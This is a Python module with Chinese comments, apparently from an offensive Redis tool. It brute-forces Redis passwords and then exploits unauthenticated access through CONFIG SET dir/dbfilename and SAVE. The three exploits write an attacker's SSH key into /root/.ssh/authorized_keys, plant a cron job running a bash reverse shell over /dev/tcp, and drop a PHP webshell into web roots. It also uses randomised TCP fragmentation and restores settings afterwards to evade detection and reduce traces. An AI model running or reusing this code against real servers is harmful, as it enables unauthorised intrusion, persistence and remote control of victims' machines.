#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
@Project : PycharmProject
@File : redis_utils.py
@Author : 星澄河阮
@Time : 2026/6/25
@脚本说明 : Redis 弱口令爆破 + 漏洞利用的业务封装(全部走 TCP 全随机分片)

设计要点:
1. 暴露 LoginStatus 枚举 + LoginResult dataclass,统一爆破结果类型
2. try_redis_login 区分 socket/OS 异常 → UNREACHABLE / 协议异常 → ERROR / 密码错 → DENIED
3. 3 个 unauthorized_* 加输入校验 + 利用前后恢复 dir/dbfilename 原值,留痕最小化
4. 所有 Redis 命令发送都通过 RedisRawClient → 自动走全随机 TCP 分片(无开关)
5. Round 5 加固: SSH 公钥 fingerprint 调试 + WebShell 路径软链审计 + 反弹 Shell IP 白名单警告
"""
from __future__ import annotations

import base64
import hashlib
import ipaddress
import logging
import os
import random
import re
import socket
import time
from pathlib import Path
from typing import Optional

from .login_result import LoginResult, LoginStatus
from .redis_raw_client import RedisAuthError, RedisError, RedisRawClient
from tools.result_writer import mask_credential

logger = logging.getLogger(__name__)

# 向后兼容:外部从 tools.redis_utils import LoginStatus / LoginResult 仍可用
__all__ = [
    "LoginStatus",
    "LoginResult",
    "try_redis_login",
    "unauthorized_public_key",
    "unauthorized_reverse_shell",
    "unauthorized_webshell",
]


# === 输入校验常量 ===
# Round 5:反弹 Shell 目标 IP 白名单 (默认内网,公网反弹可能被蜜罐/WAF 拦截)
ALLOWED_LHOST_RANGES = (
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
    ipaddress.ip_network("127.0.0.0/8"),
)


def _is_lhost_in_lan(ip_str):
    """检查 IP 是否在内网白名单

    Round 5:反弹 Shell 目标默认应在内网(防公网被蜜罐/WAF 拦截)。
    不在内网时由调用方决定是否 warning,不强制 reject(留决策空间)。
    """
    try:
        ip = ipaddress.ip_address(ip_str)
    except ValueError:
        return False
    return any(ip in net for net in ALLOWED_LHOST_RANGES)


def _audit_symlink_chain(path, max_depth=5):
    """审计 realpath 路径的软链接链式跟随

    Round 5:防御 `/var/www/html.evil -> /var/www/html` 通过 realpath 绕过白名单。
    用 Path.parts 逐级检查每层目录是否被替换成软链接。
    返回 (realpath, symlinks_chain_list)
    """
    real = os.path.realpath(path)
    symlinks_found = []
    parent = Path(path)
    for _ in range(max_depth):
        if not parent.exists():
            break
        if parent.is_symlink():
            target = os.readlink(str(parent))
            symlinks_found.append(f"{parent} -> {target}")
        if parent == parent.parent:
            break
        parent = parent.parent
    return real, symlinks_found


# L6:WebShell filename 必须小写 .php 后缀,且只允许一个 .(防 polyglot 如 shell.php.jpg),
# 防 Apache mod_mime 多后缀解析(shell.php.x.txt)绕过后缀检查
WEBSHELL_FILENAME_RE = re.compile(r"^[a-z0-9][a-z0-9_-]{0,62}\.php$")
WEBSHELL_PATH_ALLOWLIST = (
    "/opt/lampp/htdocs/",
    "/var/www/html/",
    "/usr/local/nginx/html/",
    "/srv/www/",
)
SSH_KEY_PREFIXES = ("ssh-rsa ", "ssh-ed25519 ", "ecdsa-sha2-", "sk-")
# SSH 公钥 comment 校验:禁止 shell 元字符 + 控制字符(防注入),
# 允许中文 / emoji / Unicode(OpenSSH 实际支持任意字符,只拒绝换行/控制字符)
SSH_COMMENT_RE = re.compile(r"^[^\x00-\x1f&|;$`()<>!\\\"'\n\r]+$")
# SSH 公钥类型对应的 base64 解码最小字节数(SSH wire format)
# ed25519: 11(type) + 4(len) + 32(key) + 4(len) = 51
# ssh-rsa: ≥144 (1024-bit RSA min, 含 type/e/n mpints)
# ecdsa nistp256: ≥104 (含 type/curve/Q/uncompressed point)
SSH_KEY_TYPE_MIN_DECODED = {
    'ssh-rsa': 144,
    'ssh-ed25519': 51,
    'ecdsa-sha2-nistp256': 104,
    'ecdsa-sha2-nistp384': 152,
    'ecdsa-sha2-nistp521': 200,
}

# M4:写入目标白名单,集中防御 — 任何新增 unauthorized_* 函数必须显式扩展此常量
# WebShell 路径(动态)走 _validate_webshell_path 单独校验,不入此清单
_ALLOWED_WRITE_TARGETS = frozenset({
    ('/root/.ssh', 'authorized_keys'),   # SSH 公钥写入
    ('/var/spool/cron', 'root'),         # crontab 反弹 Shell
})


# ============================================================
# Section: 登录验证(走 TCP 全随机分片)
# ============================================================
def try_redis_login(host, port, password, timeout=3, delay=0, username=None,
                    server_type="auto", no_split=False):
    """轻量爆破验证(走 TCP 全随机分片),返回 LoginResult

    Round 3: 加 server_type + no_split 参数透传给 RedisRawClient。

    异常分类:
    - RedisAuthError → DENIED(密码错 / PING 异常)
    - socket.timeout / OSError(含 ConnectionResetError) → UNREACHABLE(不计入 error_count)
    - RedisError → ERROR(协议层错误,计入 error_count)
    - 其它 Exception → ERROR(兜底,见下方 L10 说明)

    delay > 0 时,在 worker 入口 sleep(带 ±30% jitter),让节流在 worker 内并发生效,
    而不是阻塞主循环的 as_completed 消费(否则多线程降级为串行)。

    L4:username=None(默认)走 default user;显式传入走非 default user(Redis 6+ ACL)。

    L10:`except Exception` 不吞 KeyboardInterrupt / SystemExit(继承 BaseException 而非 Exception),
    只兜底协议层 ValueError / UnicodeDecodeError / AttributeError 等。RedisRawClient 内
    ConnectionResetError 是 OSError 子类,被 except (socket.timeout, OSError) 捕获归 UNREACHABLE。
    """
    if delay > 0:
        time.sleep(delay * random.uniform(0.7, 1.3))
    try:
        with RedisRawClient(host=host, port=port, password=password,
                            username=username,
                            connect_timeout=timeout,
                            server_type=server_type,
                            no_split=no_split):
            # 与 try_mysql_login 对齐 — SUCCESS 时在 error_msg 里放命中消息(masked)
            # 让 run_brute 统一打日志,scan_single 不再重复格式化
            # v3.0 codereview B-006: 补 `用户名: anonymous | 密码: ***` 标准模板 (默认走 default user, redis 6+ 走 ACL 时 user 是 args.username)
            msg = f"[+] {host}:{port} 存在弱口令! 用户名: {username or 'default'} | 密码: {mask_credential(password)}"
            return LoginResult(status=LoginStatus.SUCCESS, password=password, error_msg=msg)
    except RedisAuthError:
        return LoginResult(status=LoginStatus.DENIED, password=password)
    except (socket.timeout, OSError) as e:
        return LoginResult(status=LoginStatus.UNREACHABLE,
                           password=password, error_msg=str(e))
    except RedisError as e:
        return LoginResult(status=LoginStatus.ERROR,
                           password=password, error_msg=str(e))
    except (ValueError, UnicodeDecodeError, AttributeError, KeyError, IndexError) as e:
        # L10:缩小兜底范围到已知协议解析异常;真正未知的 Exception 上抛
        # 由主循环 future.result() 接住(不再静默吞掉,便于发现未知 bug)
        return LoginResult(status=LoginStatus.ERROR,
                           password=password, error_msg=f"协议解析异常 ({type(e).__name__}): {e}")


# ============================================================
# Section: 利用层(走 TCP 全随机分片)
# ============================================================
def _validate_webshell_path(web_path, filename):
    """WebShell 路径校验:realpath 必须落在白名单目录,filename 必须符合 .php 后缀命名

    用 os.path.commonpath 做段级前缀比较,避免 `/var/www/html.evil/` 绕过
    `/var/www/html` 白名单(原 startswith 实现无路径分隔符边界)。
    """
    real_dir = os.path.realpath(web_path)
    # Round 5:realpath 之后审计软链接链路,防止 `/var/www/html.evil -> /var/www/html` 绕过白名单
    real_dir_audited, symlinks = _audit_symlink_chain(web_path)
    if symlinks:
        # 记录软链链路, 不强制 reject (中间路径可能合理软链接)
        logger.debug(f"WebShell 路径软链接链路 ({len(symlinks)} 层): {symlinks}")
    allowed_real = [os.path.realpath(p) for p in WEBSHELL_PATH_ALLOWLIST]

    def _in_allowlist(target, allowed):
        if target == allowed:
            return True
        try:
            return os.path.commonpath([target, allowed]) == allowed
        except ValueError:
            # 跨盘或路径异常 → 不在白名单
            return False

    if not any(_in_allowlist(real_dir, ar) for ar in allowed_real):
        raise ValueError(f"web_path 不在白名单: {real_dir} (允许: {WEBSHELL_PATH_ALLOWLIST})")
    if not WEBSHELL_FILENAME_RE.match(filename):
        raise ValueError(f"filename 不合法(必须 1-64 字符 [A-Za-z0-9._-].php): {filename}")
    return real_dir


def _validate_ssh_public_key(public_key_text):
    """SSH 公钥归一化 + 严格格式校验,防御 authorized_keys 多行 payload 污染

    校验项:
    1. 归一化(折叠空白)
    2. 前缀必须为合法 SSH key 类型
    3. 段数精确 == 2(<type> <b64>)或 3(<type> <b64> <comment>)— 拒绝更多段
    4. comment 字段(若存在)必须为 SSH 合法字符(防 shell 元字符注入)
    5. base64 部分解码成功且长度合理(RSA/ED25519 至少 64 字节)
    """
    normalized = " ".join(public_key_text.split())
    if not normalized:
        raise ValueError("公钥为空")
    if not any(normalized.startswith(prefix) for prefix in SSH_KEY_PREFIXES):
        raise ValueError(f"公钥前缀必须以 {SSH_KEY_PREFIXES} 之一开头")
    parts = normalized.split()
    if len(parts) not in (2, 3):
        raise ValueError(f"公钥段数必须为 2(<type> <b64>)或 3(+comment),实际 {len(parts)} 段")
    try:
        decoded = base64.b64decode(parts[1], validate=True)
    except Exception as e:
        raise ValueError(f"公钥 base64 部分解码失败: {e}") from e
    # 按公钥类型查最小字节数(防过短/填充攻击);未知类型用最保守下限 64
    min_len = next(
        (v for k, v in SSH_KEY_TYPE_MIN_DECODED.items() if parts[0].startswith(k)),
        64,
    )
    if len(decoded) < min_len:
        raise ValueError(
            f"公钥 {parts[0]} base64 解码后过短({len(decoded)} 字节,期望 ≥{min_len}),疑似无效"
        )
    if len(parts) == 3 and not SSH_COMMENT_RE.match(parts[2]):
        raise ValueError(f"comment 字段含非法字符(只允许 [A-Za-z0-9._@-]): {parts[2]!r}")
    # Round 5:记录 fingerprint 摘要供调试 (不强制比较,避免拒合法 key)
    # 用 hashlib.sha256[:16] hex 编码,即 ssh-keygen -lf -E sha256 输出格式
    fingerprint_hex = hashlib.sha256(decoded).digest()[:16].hex()
    logger.debug(f"SSH 公钥 {parts[0]} fingerprint (SHA256:16): {fingerprint_hex}")
    return normalized


def _validate_reverse_shell_target(ip_str, port_str):
    """反弹 Shell 目标 ip/port 严格校验

    Round 5:新增 IP 白名单 — 公网 IP warning 但不强制 reject(留用户决策空间,
    蜜罐可能用内网 IP 伪装,所以反蜜罐检测不在这里加)。
    """
    try:
        ip = ipaddress.ip_address(ip_str.strip())
    except (ValueError, TypeError) as e:
        raise ValueError(f"ip 非法: {ip_str}") from e
    # Round 5:公网 IP 警告, 不强制 reject (留用户决策空间)
    if not _is_lhost_in_lan(str(ip)):
        logger.warning(
            f"反弹 Shell 目标 {ip} 不在内网白名单 ({[str(n) for n in ALLOWED_LHOST_RANGES]}),"
            f"公网反弹可能被蜜罐/WAF 拦截"
        )
    try:
        port = int(port_str)
        if not (1 <= port <= 65535):
            raise ValueError
    except (ValueError, TypeError) as e:
        raise ValueError(f"port 非法: {port_str} (必须是 1-65535 整数)") from e
    return str(ip), port


def _assert_write_target(dir_path, dbfilename):
    """M4:写入目标白名单校验(SSH/crontab 路径必须在 _ALLOWED_WRITE_TARGETS)

    WebShell 路径不走此函数(动态,通过 _validate_webshell_path 校验)。
    新增 unauthorized_* 函数必须显式扩展 _ALLOWED_WRITE_TARGETS,否则 raise。
    """
    if (dir_path, dbfilename) not in _ALLOWED_WRITE_TARGETS:
        raise ValueError(
            f"写入目标不在白名单: ({dir_path!r}, {dbfilename!r}) "
            f"必须在 _ALLOWED_WRITE_TARGETS 或走 _validate_webshell_path 动态校验"
        )


def _dump_payload(rt, dir_path, dbfilename, payload, verify_substring):
    """Redis 持久化写文件的统一流程:改 dir → 改 dbfilename → 写入 key → save → 读回校验

    利用前后自动备份/恢复 CONFIG SET dir/dbfilename,降低留痕
    所有命令发送均走 RedisRawClient 全随机分片。

    备份用独立的 CONFIG GET dir / CONFIG GET dbfilename,不用 CONFIG GET *(Redis 7.0+ 才支持),
    Redis 5.x 抛 ERR 时会被 except 静默吞导致 finally 跳过恢复 → 留痕。

    M4:此函数是公共写入层,调用方必须在传入前完成白名单校验 —
    SSH/crontab 路径必须出现在 _ALLOWED_WRITE_TARGETS,WebShell 路径必须通过
    _validate_webshell_path(由调用方在传参前显式调用)。
    """
    # 备份原 dir/dbfilename
    try:
        orig_dir_val = rt.config_get("dir")
        orig_dbfile_val = rt.config_get("dbfilename")
        orig_dir = next(iter(orig_dir_val.values()), b"")
        orig_dbfile = next(iter(orig_dbfile_val.values()), b"")
        if isinstance(orig_dir, bytes):
            orig_dir = orig_dir.decode("utf-8", errors="replace")
        if isinstance(orig_dbfile, bytes):
            orig_dbfile = orig_dbfile.decode("utf-8", errors="replace")
        # 备份失败时(空/抛异常)用 None 哨兵,fail 时 logger.error 提示留痕
    except (OSError, ValueError, UnicodeDecodeError) as e:
        # Round 5:缩小到已知协议解析异常,与 mysql_utils.L5 对齐;真未知异常上抛
        logger.error(f"备份 dir/dbfilename 失败(将留痕): {type(e).__name__}: {e}")
        orig_dir, orig_dbfile = None, None

    try:
        if not rt.config_set("dir", dir_path):
            raise RuntimeError(f"CONFIG SET dir {dir_path} 失败")
        if not rt.config_set("dbfilename", dbfilename):
            raise RuntimeError(f"CONFIG SET dbfilename {dbfilename} 失败")
        if rt.set("hacker", payload) != "OK":
            raise RuntimeError("SET hacker 失败")
        if rt.save() != "OK":
            raise RuntimeError("SAVE 失败")
        # L7:Redis 7.x 防御式确认 — SAVE 后 LASTSAVE 返回 0 表示 server 从未成功落盘 RDB
        # (fork 失败 / 磁盘满 / 权限不足等场景下 SAVE 可能返回 OK 但 RDB 未实际写入)
        lastsave = rt.execute("LASTSAVE")
        if lastsave == 0:
            raise RuntimeError("LASTSAVE 返回 0 — RDB 未实际落盘(SAVE 失败但被吞)")
        content = rt.get("hacker")
        if content is None:
            raise RuntimeError("GET hacker 返回 None")
        if isinstance(content, bytes) and verify_substring.encode("utf-8") in content:
            return True
        return False
    finally:
        try:
            # L11:用 is not None 判定(不用 truthy)— 空字符串 b"" 也算合法值,
            # 跳过恢复会导致 dbfilename 已被改但 dir 未恢复的留痕状态
            if orig_dir is not None:
                rt.config_set("dir", orig_dir)
            if orig_dbfile is not None:
                rt.config_set("dbfilename", orig_dbfile)
        except Exception as e:
            logger.debug(f"恢复 dir/dbfilename 失败(已留痕,一般 Redis fd 已释放): {type(e).__name__}: {e}")


def _probe_dir_writable(rt, dir_path):
    """探测 Redis 视角下 dir_path 是否可访问(CONFIG SET dir 不报错即视为可访问)

    流程:备份原 dir → CONFIG SET dir <probe> → 立即 CONFIG SET dir <orig> 恢复
    不触发 SAVE,不改 Redis 持久状态。

    备份用独立 CONFIG GET dir(不用 CONFIG GET *,避免 Redis 5.x 兼容性)。
    """
    orig_dir = ""
    try:
        v = rt.config_get("dir")
        if isinstance(v, dict):
            val = next(iter(v.values()), b"")
            orig_dir = val.decode("utf-8", errors="replace") if isinstance(val, bytes) else str(val)
    except Exception as e:
        logger.warning(f"探测前备份 dir 失败: {e}")

    try:
        if rt.config_set("dir", dir_path):
            return True, None
        return False, "CONFIG SET dir 返回非 OK"
    except RedisError as e:
        return False, f"CONFIG SET dir 失败: {e}"
    except Exception as e:
        return False, f"探测异常: {e}"
    finally:
        if orig_dir:
            try:
                rt.config_set("dir", orig_dir)
            except Exception as e:
                logger.debug(f"恢复 dir 失败(留痕,一般 Redis fd 已释放): {type(e).__name__}: {e}")


def unauthorized_public_key(host, port, password, public_key_text, timeout=None):
    """利用 Redis 写入 SSH 公钥到目标机器(走 TCP 全随机分片)

    Round 7: timeout 透传 — 默认 5s,调用方可传 args.timeout (内网慢网络 15s 兜底)。
    利用前先调 try_redis_login 二次校验凭证,避免爆破命中但利用阶段凭证失效的失败。
    """
    timeout = timeout if timeout is not None else 5
    # Round 7:利用前先调 try_redis_login 二次校验 (timeout 透传)
    auth_check = try_redis_login(host, port, password, timeout=timeout)
    if auth_check.status is not LoginStatus.SUCCESS:
        logger.warning(f"[-] {host}:{port} 利用前凭证校验失败: {auth_check.error_msg}")
        return False
    pubkey = _validate_ssh_public_key(public_key_text)
    # Round 5:用归一化后的公钥 base64 部分计算 fingerprint,与 _validate_ssh_public_key 调试日志一致
    pubkey_fingerprint = hashlib.sha256(base64.b64decode(pubkey.split()[1], validate=True)).digest()[:16].hex()
    # M4:白名单校验(防御式 — 即使调用方拼错路径,这里也拦截)
    _assert_write_target("/root/.ssh", "authorized_keys")
    payload = "\n\n\n\n" + pubkey + "\n\n\n\n"
    try:
        with RedisRawClient(host=host, port=port, password=password,
                            connect_timeout=timeout) as rt:
            ok = _dump_payload(rt, "/root/.ssh", "authorized_keys",
                               payload, pubkey)
        if ok:
            logger.info(f"[+] {host}:{port} SSH 公钥写入成功 (fingerprint: {pubkey_fingerprint})")
        else:
            logger.warning(f"[-] {host}:{port} SSH 公钥写入失败(读回不匹配)")
        return ok
    except RedisError as e:
        logger.warning(f"[-] {host}:{port} 协议错误: {e}")
        return False
    except Exception as e:
        # S4:catch-all 改 logger.exception 保留堆栈(便于排查未知 bug)
        logger.exception(f"[-] {host}:{port} 异常: {e}")
        return False


def unauthorized_reverse_shell(host, port, password, lhost, lport, timeout=None):
    """利用 Redis 写入 crontab 反弹 Shell(走 TCP 全随机分片)

    Round 7: timeout 透传 — 默认 5s,调用方可传 args.timeout (内网慢网络 15s 兜底)。
    利用前先调 try_redis_login 二次校验凭证,避免爆破命中但利用阶段凭证失效的失败。
    """
    timeout = timeout if timeout is not None else 5
    # Round 7:利用前先调 try_redis_login 二次校验 (timeout 透传)
    auth_check = try_redis_login(host, port, password, timeout=timeout)
    if auth_check.status is not LoginStatus.SUCCESS:
        logger.warning(f"[-] {host}:{port} 利用前凭证校验失败: {auth_check.error_msg}")
        return False
    ip, port_num = _validate_reverse_shell_target(lhost, lport)
    # M4:白名单校验
    _assert_write_target("/var/spool/cron", "root")
    command = f"*/1 * * * * /bin/bash -i >& /dev/tcp/{ip}/{port_num} 0>&1"
    payload = "\n\n\n\n" + command + "\n\n\n\n"
    try:
        with RedisRawClient(host=host, port=port, password=password,
                            connect_timeout=timeout) as rt:
            ok = _dump_payload(rt, "/var/spool/cron", "root",
                               payload, command)
        if ok:
            logger.info(f"[+] {host}:{port} crontab 已写入(监听 {ip}:{port_num})")
        else:
            logger.warning(f"[-] {host}:{port} crontab 写入失败")
        return ok
    except RedisError as e:
        logger.warning(f"[-] {host}:{port} 协议错误: {e}")
        return False
    except Exception as e:
        # S4:catch-all 改 logger.exception 保留堆栈(便于排查未知 bug)
        logger.exception(f"[-] {host}:{port} 异常: {e}")
        return False


def unauthorized_webshell(host, port, password, webshell_code,
                          web_path="/opt/lampp/htdocs/", filename="shell.php",
                          timeout=None):
    """利用 Redis 写入 WebShell(走 TCP 全随机分片;强制白名单路径 + .php 后缀 + 写入前探测)

    Round 7: timeout 透传 — 默认 5s,调用方可传 args.timeout (内网慢网络 15s 兜底)。
    利用前先调 try_redis_login 二次校验凭证,避免爆破命中但利用阶段凭证失效的失败。
    """
    timeout = timeout if timeout is not None else 5
    # Round 7:利用前先调 try_redis_login 二次校验 (timeout 透传)
    auth_check = try_redis_login(host, port, password, timeout=timeout)
    if auth_check.status is not LoginStatus.SUCCESS:
        logger.warning(f"[-] {host}:{port} 利用前凭证校验失败: {auth_check.error_msg}")
        return False
    real_dir = _validate_webshell_path(web_path, filename)
    # M4:WebShell 路径已通过 _validate_webshell_path 校验(_ALLOWED_WRITE_TARGETS 是
    # 静态白名单,动态 WebShell 路径不入此清单),不再调用 _assert_write_target
    payload = "\n\n\n\n" + webshell_code + "\n\n\n\n"
    try:
        with RedisRawClient(host=host, port=port, password=password,
                            connect_timeout=timeout) as rt:
            target_ok, target_err = _probe_dir_writable(rt, real_dir)
            if not target_ok:
                logger.warning(f"[-] {host}:{port} WebShell 目标目录不可访问: {real_dir}")
                logger.warning(f"    探测错误: {target_err}")
                base_ok, base_err = _probe_dir_writable(rt, "/var/spool/cron")
                if base_ok:
                    logger.warning(
                        f"    Redis 进程文件系统视图受限:{real_dir} 不可访问但 /var/spool/cron 可写,"
                        f"通常为 systemd ProtectSystem/RootDirectory 沙箱隔离。"
                    )
                    logger.warning(
                        f"    建议:走菜单 2 (crontab 反弹 Shell) 或 SSH 直接写文件。"
                    )
                else:
                    logger.warning(
                        f"    Redis 文件系统视图严重受限(/var/spool/cron 也不可写: {base_err}),"
                        f"WebShell 写入不可行。"
                    )
                return False

            ok = _dump_payload(rt, real_dir, filename,
                               payload, webshell_code)
        if ok:
            logger.info(f"[+] {host}:{port} WebShell 已写入 {real_dir}/{filename}")
        else:
            logger.warning(f"[-] {host}:{port} WebShell 写入失败")
        return ok
    except RedisError as e:
        logger.warning(f"[-] {host}:{port} 协议错误: {e}")
        return False
    except Exception as e:
        # S4:catch-all 改 logger.exception 保留堆栈(便于排查未知 bug)
        logger.exception(f"[-] {host}:{port} 异常: {e}")
        return False